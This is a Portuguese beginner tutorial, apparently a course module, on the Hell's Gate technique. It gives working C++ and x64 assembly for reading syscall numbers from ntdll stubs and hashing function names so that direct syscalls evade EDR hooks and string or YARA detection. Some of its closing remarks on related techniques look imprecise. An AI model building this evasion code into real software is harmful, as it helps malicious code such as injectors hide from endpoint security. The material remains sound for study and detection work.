# 📘 4.4 — Hell's Gate: Recuperação Dinâmica do Número de Syscall (SSN) — Nível Iniciante

> **Objetivo:** Entender o que é um SSN (System Service Number), por que ele muda entre versões do Windows, como o Hell's Gate recupera o SSN dinamicamente do stub da `ntdll`, e como codar o `HellsGate` / `HellDescent` em assembly x64. Escrito para quem nunca ouviu falar de syscall, SSN ou assembly.

---

## 🧩 1. O Conceito (com suas palavras)

No módulo 1.3, você viu que uma **system call** é a transição do User Mode para o Kernel Mode. No x64, a instrução `syscall` faz essa transição, e o **número do serviço** (o **SSN** — System Service Number) é colocado no registrador `EAX` antes da instrução. O kernel usa esse número para indexar a **SSDT** (System Service Descriptor Table) e chamar a função correta.

**O problema:** os SSNs **não são fixos**. Eles mudam entre versões do Windows e até entre níveis de patch. Se você hardcodar `NtOpenProcess = 0x26`, o seu código vai funcionar em uma versão do Windows, mas **quebrar** em outra.

**A solução do Hell's Gate:** em vez de hardcodar o SSN, você **lê o SSN dinamicamente** do **stub** da `ntdll.dll` em memória. O stub é a pequena sequência de instruções que a Microsoft coloca no início de cada função `Nt*`. O SSN está sempre em um **offset conhecido** do stub.

**Por que isso importa?**
Porque, com o SSN correto, você pode executar a instrução `syscall` **diretamente** (sem chamar a `ntdll`), **contornando** os hooks do EDR. O Hell's Gate é a base para as técnicas de **direct syscalls** e **indirect syscalls**.

**Analogia:** O SSN é como o **número do prato** em um restaurante. O cardápio (SSDT) muda de restaurante para restaurante (versão do Windows). O Hell's Gate é como **ler o número do prato no cardápio** (o stub da `ntdll`) em vez de tentar adivinhar.

---

## 🧠 2. A Lógica: Como o Hell's Gate Funciona (Passo a Passo)

### 2.1 O Stub de Syscall Limpo

Cada função `Nt*` na `ntdll` tem um **stub** que faz a transição para o kernel. O stub é assim:

```
offset  bytes           instruction
0       4C 8B D1        mov r10, rcx          ; salva o primeiro argumento (convenção NT)
3       B8 XX 00 00 00  mov eax, SSN          ; carrega o SSN no EAX
8       F6 04 25 ...    test byte [SharedUserData+0x308], 1
...     0F 05           syscall               ; transição para o kernel
...     C3              ret
```

**Observação importante:** os bytes 3 e 4 são sempre `B8` seguidos pelo **byte menos significativo do SSN**. O SSN está no **offset 4** do stub (bytes 4 e 5, formato little-endian WORD).

**A fórmula do Hell's Gate:**
```
SSN = *(WORD*)(stubAddress + 4)
```

### 2.2 O Problema: O Stub Pode Estar Hookado

Se um EDR já tiver **hookado** o stub (com um `JMP`), o padrão `4C 8B D1 B8` **não existe mais**. O stub fica assim:

```
E9 XX XX XX XX  JMP to_trampoline  (em vez de 4C 8B D1 B8 ...)
```

A verificação `stub[0] == 0x4C && stub[3] == 0xB8` **falha**. O SSN **não pode** ser recuperado. É para isso que existe o **Halo's Gate** (o próximo módulo).

### 2.3 As Estruturas do Hell's Gate

| Estrutura | O que guarda |
| :--- | :--- |
| `VX_TABLE_ENTRY` | O endereço do stub (`pAddress`), o hash do nome (`dwHash`), e o SSN recuperado (`wSystemCall`). |
| `VX_TABLE` | Uma coleção de `VX_TABLE_ENTRY`, uma por função alvo (ex: `NtAllocateVirtualMemory`, `NtCreateThreadEx`, `NtWriteVirtualMemory`). |

### 2.4 As Funções Principais

| Função | O que faz |
| :--- | :--- |
| `GetImageExportDirectory` | Analisa os cabeçalhos PE da `ntdll` na memória para localizar o `IMAGE_EXPORT_DIRECTORY`. |
| `GetVxTableEntry` | Percorre o EAT (Export Address Table) para encontrar a função correspondente ao hash. Lê o SSN do stub. |
| `HellsGate` (asm) | Armazena o SSN em uma variável global. |
| `HellDescent` (asm) | Executa a instrução `syscall` com o SSN armazenado. |

### 2.5 A Pesquisa por Hash (Por Que Não Usar Strings)

Os nomes das funções (`NtOpenProcess`) **nunca** são armazenados como strings em texto claro. Em vez disso, um **hash** (no estilo **djb2**) é calculado em tempo de compilação e incorporado como uma constante. Em runtime, o EAT calcula o hash de cada nome exportado e compara com a constante.

**Por que isso?**
- **Impede a descoberta de strings:** o `strings` não encontra `NtOpenProcess`.
- **Impede a correspondência de regras YARA** estáticas em cadeias de nomes de funções NT conhecidas.

---

## 💻 3. O Código: Hell's Gate (Linha por Linha)

Aqui estão as funções essenciais do curso, explicadas linha por linha.

### 3.1 `GetImageExportDirectory` — Localiza o Export Directory

```cpp
PIMAGE_EXPORT_DIRECTORY GetImageExportDirectory(PVOID pModuleBase) {
    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)pModuleBase;
    PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((DWORD_PTR)pModuleBase + pDosHeader->e_lfanew);
    DWORD exportDirectoryRVA = pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    return (PIMAGE_EXPORT_DIRECTORY)((DWORD_PTR)pModuleBase + exportDirectoryRVA);
}
```

**O que cada linha faz:**
- `PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)pModuleBase;` → obtém o DOS Header.
- `PIMAGE_NT_HEADERS pNtHeaders = ...` → obtém o NT Header.
- `DWORD exportDirectoryRVA = ...` → obtém o **RVA** do Export Directory.
- `return (PIMAGE_EXPORT_DIRECTORY)(...)` → retorna o ponteiro para o Export Directory.

### 3.2 `GetVxTableEntry` — Encontra a Função e Lê o SSN

```cpp
BOOL GetVxTableEntry(PVOID pModuleBase, PIMAGE_EXPORT_DIRECTORY pImageExportDirectory, PVX_TABLE_ENTRY pVxTableEntry) {
    PDWORD pdwAddressOfFunctions = (PDWORD)((DWORD_PTR)pModuleBase + pImageExportDirectory->AddressOfFunctions);
    PDWORD pdwAddressOfNames = (PDWORD)((DWORD_PTR)pModuleBase + pImageExportDirectory->AddressOfNames);
    PWORD pwAddressOfNameOrdinals = (PWORD)((DWORD_PTR)pModuleBase + pImageExportDirectory->AddressOfNameOrdinals);

    for (DWORD dwIdx = 0; dwIdx < pImageExportDirectory->NumberOfNames; dwIdx++) {
        char* pszFunctionName = (char*)((DWORD_PTR)pModuleBase + pdwAddressOfNames[dwIdx]);

        if (djb2(pszFunctionName) == pVxTableEntry->dwHash) {
            DWORD_PTR dwFunctionRVA = pdwAddressOfFunctions[pwAddressOfNameOrdinals[dwIdx]];
            pVxTableEntry->pAddress = (PVOID)((DWORD_PTR)pModuleBase + dwFunctionRVA);

            BYTE* pStub = (BYTE*)pVxTableEntry->pAddress;
            if (pStub[0] == 0x4C && pStub[3] == 0xB8) {
                pVxTableEntry->wSystemCall = *(WORD*)(pStub + 4);
                return TRUE;
            }
            return FALSE;
        }
    }
    return FALSE;
}
```

**O que cada linha faz:**
- `pdwAddressOfFunctions` / `pdwAddressOfNames` / `pwAddressOfNameOrdinals` → as três tabelas do EAT.
- `for (DWORD dwIdx = 0; dwIdx < ...->NumberOfNames; dwIdx++)` → percorre cada nome de função exportada.
- `char* pszFunctionName = ...` → obtém o nome da função.
- `if (djb2(pszFunctionName) == pVxTableEntry->dwHash)` → compara o hash do nome com o hash procurado.
- `dwFunctionRVA = pdwAddressOfFunctions[pwAddressOfNameOrdinals[dwIdx]];` → obtém o RVA da função.
- `pVxTableEntry->pAddress = (PVOID)(... + dwFunctionRVA);` → obtém o endereço virtual.
- `BYTE* pStub = (BYTE*)pVxTableEntry->pAddress;` → obtém o ponteiro para o stub.
- `if (pStub[0] == 0x4C && pStub[3] == 0xB8)` → verifica se o stub está **limpo** (não hookado).
- `pVxTableEntry->wSystemCall = *(WORD*)(pStub + 4);` → lê o SSN do offset 4.
- `return TRUE;` → sucesso.
- `return FALSE;` → falha (stub hookado).

### 3.3 `HellsGate` e `HellDescent` (Assembly x64)

```asm
; HellsGate: armazena o SSN em uma variável global
HellsGate PROC
    mov [HellsGate_SSN], ecx
    ret
HellsGate ENDP

; HellDescent: executa a syscall com o SSN armazenado
HellDescent PROC
    mov r10, rcx
    mov eax, [HellsGate_SSN]
    syscall
    ret
HellDescent ENDP
```

**O que cada linha faz:**
- `HellsGate`: `mov [HellsGate_SSN], ecx` → armazena o SSN (passado em `ecx`) na variável global.
- `HellDescent`: `mov r10, rcx` → salva o primeiro argumento em `r10` (convenção NT).
- `mov eax, [HellsGate_SSN]` → carrega o SSN em `EAX`.
- `syscall` → executa a transição para o kernel.
- `ret` → retorna.

**Atenção:** o assembly x64 usa a **convenção de chamada do Windows** (`rcx`, `rdx`, `r8`, `r9` para os 4 primeiros argumentos). O `HellsGate` recebe o SSN em `ecx` (o primeiro argumento). O `HellDescent` recebe os argumentos da syscall (que são passados em `rcx`, `rdx`, `r8`, `r9`, e a pilha).

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, com o assembly x64).
2. **Rode** o programa. Ele deve resolver a `NtAllocateVirtualMemory` (ou outra função) pelo hash e imprimir o SSN recuperado.
3. **Compare** o SSN com o valor esperado para a sua versão do Windows. Você pode ver o SSN no x64dbg (desmontando a `NtAllocateVirtualMemory`).
4. **Conclusão:** Se o SSN recuperado bate com o valor esperado, você **entendeu** o Hell's Gate.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O stub está hookado:** se o EDR hookou a `ntdll`, o padrão `4C 8B D1 B8` não existe mais. O `GetVxTableEntry` retorna `FALSE`. **Solução:** use o **Halo's Gate** (o próximo módulo), que lida com stubs hookados.
- **O hash não bate:** verifique se você usou o **mesmo algoritmo** (djb2) para calcular o hash e para resolvê-lo.
- **O EDR vê:** a análise do EAT da `ntdll` a partir do User Mode é **detectável** por EDRs que monitoram padrões de análise de PE. Além disso, o **ETW do kernel** (`Microsoft-Windows-Kernel-Process`) registra chamadas de sistema. Uma syscall com um **endereço de retorno fora da `ntdll`** é anômala. A evasão de string por hash impede a análise de strings, mas **não** a análise comportamental.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Halo's Gate:** estude como o Halo's Gate lida com stubs hookados (ele procura o SSN nos stubs **vizinhos**).
- **Tartarus' Gate:** estude a variante que faz o mesmo para `ntdll` e `win32u.dll`.
- **SysWhispers3:** estude a implementação de produção (gera o código assembly automaticamente).
- **Indirect Syscalls:** estude como executar a `syscall` a partir do seu próprio código, mas com o **endereço de retorno** dentro da `ntdll` (para preservar a pilha de chamadas).
